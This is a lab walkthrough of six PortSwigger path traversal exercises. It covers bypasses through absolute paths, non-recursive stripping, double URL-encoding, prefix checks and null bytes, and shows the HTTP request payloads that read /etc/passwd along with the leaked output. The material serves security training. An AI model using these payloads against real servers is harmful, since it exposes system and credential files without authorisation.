# Path Traversal - PortSwigger Web Security Academy

![Path Traversal](images/overview/path-traversal.png)

﷽

## Concept

Path traversal is when the app takes a filename from your request and hands it to the operating system without checking where it actually points. The app expects you to ask for `cat.jpg` from the images folder. `../` edits that note mid-handoff - each sequence climbs a floor of the directory tree, and `../../../etc/passwd` drops you at the filesystem root with the password file, source code, and configuration all within reach. It is file inclusion by accident: the server reads something it was never supposed to show you.

The flaw usually traces back to one of a few habits:

- **No validation:** the filename is appended to an images directory with no checks, so `filename=../../../etc/passwd` reads the system password file.
- **Blocked traversal, absolute path accepted:** `../` is rejected but if the input is treated as a full path, `/etc/passwd` is read directly with no traversal sequences needed.
- **Strip-once (non-recursive) filters:** `../` is removed a single time only, so nested `..//..//` collapses back into a fresh `../` after sanitization - the filter digs the hole it was meant to fill.
- **Decode-after-check:** the block runs before a secondary URL-decode, so double-encoded `%252e%252e%252f` passes the check and only becomes `../` once decoded later.
- **Prefix checks:** validation only confirms the path starts with an allowed folder (e.g. `/var/www/images/`), so appending `../../../etc/passwd` after the prefix passes the check and still escapes to the root.
- **Extension checks with null byte:** the filename must end with an expected extension, but `%00` terminates the path string early in many file APIs, so `../../../etc/passwd%00.png` reads the password file while the trailing `.png` satisfies the extension check.

Prevention is hygiene, not a single switch: keep user input out of filesystem calls where possible, and where it must go in, canonicalize the final resolved path and prove it still lives inside the allowed directory before opening any file.

---

---

<details>
<summary>1. File path traversal, simple case</summary>

**Screenshots:**

![Open lab page](images/01-file-path-traversal-simple-case/open-page.png)
![Burp Proxy history shows parameter filename=10.jpg](images/01-file-path-traversal-simple-case/burp-history-filename-10.jpg.png)
![Repeater original image response filename=10.jpg](images/01-file-path-traversal-simple-case/repeater-original-image-10.jpg.png)
![Repeater filename=../../../etc/passwd leaks /etc/passwd content](images/01-file-path-traversal-simple-case/repeater-traversal-etc-passwd-leaked.png)
![Final state after path traversal](images/01-file-path-traversal-simple-case/01-final-state.png)

The filename is appended to `/var/www/images/` with no validation. Submitting `filename=../../../etc/passwd` lets three `../` sequences step up to the filesystem root, and the server reads `/etc/passwd`.

Request:

```
GET /image?filename=../../../etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
...
```



Root cause: Filename appended to the images directory with no validation; ../ sequences escape to the filesystem root.
</details>

---

<details>
<summary>2. File path traversal, traversal sequences blocked with absolute path bypass</summary>

**Screenshots:**

![Open lab page](images/02-absolute-path-bypass/open-page.png)
![Burp Proxy history shows parameter filename=1.jpg](images/02-absolute-path-bypass/burp-history-filename-1.jpg.png)
![Repeater original image response filename=1.jpg](images/02-absolute-path-bypass/repeater-original-image-1.jpg.png)
![Repeater filename=../../../etc/passwd blocked 400 No such file](images/02-absolute-path-bypass/repeater-traversal-blocked-no-such-file.png)
![Repeater filename=/etc/passwd absolute path bypass leaks /etc/passwd](images/02-absolute-path-bypass/repeater-absolute-path-etc-passwd-leaked.png)
![Final state after absolute path bypass](images/02-absolute-path-bypass/02-final-state.png)

Traversal sequences (`../`) are blocked, but the filename is treated as relative to the default working directory. An absolute path starting at the filesystem root is read directly with no `../` needed.

Blocked request:

```
GET /image?filename=../../../etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```
Response: `400 No such file`

Bypass request:

```
GET /image?filename=/etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```



Root cause: ../ sequences are blocked but absolute paths are accepted; filename treated as a path relative to the working directory.
</details>

---

<details>
<summary>3. File path traversal, traversal sequences stripped non-recursively</summary>

**Screenshots:**

![Open lab page](images/03-non-recursive-stripping/open-page.png)
![Burp Proxy history shows parameter filename=18.jpg](images/03-non-recursive-stripping/burp-history-filename-18.jpg.png)
![Repeater original image response filename=18.jpg](images/03-non-recursive-stripping/repeater-original-image-18.jpg.png)
![Repeater nested traversal leaks /etc/passwd content](images/03-non-recursive-stripping/repeater-nested-traversal-etc-passwd-leaked.png)
![Final state after non-recursive stripping bypass](images/03-non-recursive-stripping/03-final-state.png)

The application strips `../` only once (non-recursively). Submitting `filename=..//..//..//etc/passwd` means the inner `../` sequences are removed, and the remaining characters re-form `../` after sanitization.

Request:

```
GET /image?filename=..//..//..//etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```



Root cause: ../ stripped only once (non-recursively); nested sequences re-form into ../ after sanitization.
</details>

---

<details>
<summary>4. File path traversal, traversal sequences stripped with superfluous URL-decode</summary>

**Screenshots:**

![Open lab page](images/04-superfluous-url-decode/open-page.png)
![Burp Proxy history shows parameter filename=1.jpg](images/04-superfluous-url-decode/burp-history-filename-1.jpg.png)
![Repeater original image response filename=1.jpg](images/04-superfluous-url-decode/repeater-original-image-1.jpg.png)
![Burp Decoder URL-encode slash as %2f](images/04-superfluous-url-decode/burp-decoder-slash-%2f.png)
![Repeater single encoded ..%2f..%2f..%2fetc/passwd blocked 400 No such file](images/04-superfluous-url-decode/repeater-single-encoded-blocked-no-such-file.png)
![Burp Decoder double URL-encode slash as %25%32%66](images/04-superfluous-url-decode/burp-decoder-double-encoded-%25%32%66.png)
![Repeater double encoded traversal leaks /etc/passwd](images/04-superfluous-url-decode/repeater-double-encoded-etc-passwd-leaked.png)
![Final state after double-encoding bypass](images/04-superfluous-url-decode/04-final-state.png)

The block check runs before a superfluous URL-decode. Single-encoded traversal is still seen and blocked, but double-encoded `%252f` passes the check and only becomes `/` during the later decode.

Single-encoded (blocked):

```
GET /image?filename=..%2f..%2f..%2fetc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```
Response: `400 No such file`

Double-encoded (bypasses check):

```
GET /image?filename=..%25%32%66..%25%32%66..%25%32%66etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

After the first decode `%25%32%66` → `%2f`, then the second decode `%2f` → `/`, yielding `../../../etc/passwd`.

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```



Root cause: Block check runs before URL-decode; double-encoded traversal passes the check and becomes ../ during later decoding.
</details>

---

<details>
<summary>5. File path traversal, validation of start of path</summary>

**Screenshots:**

![Open lab page](images/05-start-of-path-validation/open-page.png)
![Burp Proxy history shows parameter filename=/var/www/images/1.jpg](images/05-start-of-path-validation/burp-history-filename-var-www-images-1.jpg.png)
![Repeater original image response /var/www/images/1.jpg](images/05-start-of-path-validation/repeater-original-image-var-www-images-1.jpg.png)
![Repeater /var/www/images/../../../etc/passwd leaks /etc/passwd content](images/05-start-of-path-validation/repeater-var-www-images-traversal-etc-passwd-leaked.png)
![Final state after start-of-path validation bypass](images/05-start-of-path-validation/05-final-state.png)

Validation only checks that the path starts with the expected folder `/var/www/images`. Keeping that prefix and appending `../../../etc/passwd` passes the check and still traverses to the root.

Request:

```
GET /image?filename=/var/www/images/../../../etc/passwd HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```



Root cause: Only the path prefix is validated; appending ../ after the allowed prefix passes the check and escapes the directory.
</details>

---

<details>
<summary>6. File path traversal, validation of file extension with null byte bypass</summary>

**Screenshots:**

![Open lab page](images/06-null-byte-bypass/open-page.png)
![Burp Proxy history shows parameter filename=2.jpg](images/06-null-byte-bypass/burp-history-filename-2.jpg.png)
![Repeater original image response filename=2.jpg](images/06-null-byte-bypass/repeater-original-image-2.jpg.png)
![Repeater filename=../../../etc/passwd%00.png leaks /etc/passwd content](images/06-null-byte-bypass/repeater-null-byte-etc-passwd-leaked.png)
![Final state after null byte bypass](images/06-null-byte-bypass/06-final-state.png)

The filename must end with the expected extension, but the null byte `%00` terminates the path string early. Submitting `filename=../../../etc/passwd%00.png` lets the server read `../../../etc/passwd` while the trailing `.png` satisfies the extension check.

Request:

```
GET /image?filename=../../../etc/passwd%00.png HTTP/1.1
Host: <lab-id>.web-security-academy.net
```

Response body (excerpt):

```
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
```



Root cause: Extension check satisfied by trailing extension while null byte (%00) terminates the path string early, bypassing the extension requirement.
</details>
